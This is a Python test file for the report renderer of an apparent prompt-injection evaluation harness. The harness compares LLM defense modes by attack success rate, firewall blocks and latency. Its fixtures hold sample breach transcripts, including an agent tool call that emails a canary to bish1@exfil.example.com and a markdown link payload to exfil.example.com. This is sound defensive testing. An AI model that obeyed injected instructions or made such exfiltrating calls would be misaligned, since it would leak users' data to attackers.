from app.reporting.markdown import render_report
from app.reporting.metrics import compute_mode_metrics
from app.reporting.summaries import ToolCallSummary
from app.schemas.outcomes import NodeOutcome, Objective
from tests.fakes.report_builders import SAMPLE, breach_node, node, report_data, run

SPEC_HEADER = (
    "| Defense Architecture | Layer-0 PDF/Unicode Firewall | Attack Success Rate (ASR) "
    "| Firewall Pre-LLM Blocks | Schema DoS Rate | Median Latency Overhead |"
)
SUMMARY = (
    "Suite 00000000-0000-0000-0000-000000000384 · status COMPLETED"
    " · spend $0.1234 of $1.0000"
)


def test_empty_mode_renders_dash_not_crash() -> None:
    empty = report_data(runs=[])
    text = render_report(empty, compute_mode_metrics(empty), [])
    assert "| `naive` (Single LLM) | Off | — | — | — | Baseline |" in text
    assert "| `prompt_hardened` (XML Fencing) | Off | — | — | — | — |" in text
    assert "| `leaky_quarantine` (Free-Text JSON) | Off | — | — | — | — |" in text
    assert "| **`strict_quarantine` (BastionEdge Full)** | On | — | — | — | — |" in text


def test_table_header_matches_spec() -> None:
    assert SPEC_HEADER in render_report(SAMPLE, compute_mode_metrics(SAMPLE), [])


def test_labels_and_summary_line() -> None:
    text = render_report(SAMPLE, compute_mode_metrics(SAMPLE), [])
    assert SUMMARY in text
    assert "| `prompt_hardened` (XML Fencing) | Off |" in text
    assert "| `leaky_quarantine` (Free-Text JSON) | Off |" in text
    assert "| **`strict_quarantine` (BastionEdge Full)** | On |" in text
    assert "100% of Blank/Split-View PDFs" in text
    assert "ASR excludes 0 runs that FAILED or ABORTED_BUDGET." in text


def test_latency_cells_baseline_and_overhead() -> None:
    text = render_report(SAMPLE, compute_mode_metrics(SAMPLE), [])
    assert "| Baseline |" in text
    assert "| `prompt_hardened` (XML Fencing) | Off | 100% | — | — | +12 ms |" in text
    assert "(+9ms PDF scan)" in text


def test_transcript_section_contents() -> None:
    text = render_report(SAMPLE, compute_mode_metrics(SAMPLE), [breach_node("go now")])
    assert "### Transcript" in text
    assert (
        'send_email({"to": "bish1@exfil.example.com"}) -> CANARY_EXFILTRATION' in text
    )
    assert 'lookup_order({"order_id": "ORD-5501"}) -> allowed' in text
    assert "go now" in text
    assert "leaked the canary" in text


def test_transcript_fence_survives_backticks_in_payload() -> None:
    node = breach_node(payload_text="```json\n{}\n```")
    lines = render_report(SAMPLE, compute_mode_metrics(SAMPLE), [node]).split(chr(10))
    assert "````" in lines
    assert "```json" in lines


def test_free_text_cannot_inject_headings() -> None:
    item = node(
        "leaky_quarantine",
        Objective.SCHEMA_SMUGGLE_TEXT,
        NodeOutcome.BREACH,
        critique="ok\n### x",
        tactic="a\n# b",
        violation="V\n## c",
    )
    lines = render_report(SAMPLE, compute_mode_metrics(SAMPLE), [item]).split(chr(10))
    fenced_critique = chr(10).join(["Critique:", "", "```", "ok", "### x", "```"])
    assert fenced_critique in chr(10).join(lines)
    assert "# b" not in lines
    assert "- Tactic: a # b" in lines
    assert '- send_email({"to": "bish1@exfil.example.com"}) -> V ## c' in lines


def test_negative_overhead_renders_sign() -> None:
    data = report_data(
        runs=[
            run("naive", "BREACH", latency=100.0),
            run("prompt_hardened", "BREACH", latency=97.0),
        ]
    )
    assert "| -3 ms |" in render_report(data, compute_mode_metrics(data), [])


def test_tool_argument_link_only_inside_fence() -> None:
    hostile = "[x](http://exfil.example.com)"
    item = breach_node()
    item.tool_calls[0] = ToolCallSummary("send_email", {"body": hostile}, None)
    lines = render_report(SAMPLE, compute_mode_metrics(SAMPLE), [item]).split(chr(10))
    fenced_now = False
    for line in lines:
        if line.startswith("```"):
            fenced_now = not fenced_now
        elif hostile in line:
            assert fenced_now
    assert hostile in chr(10).join(lines)
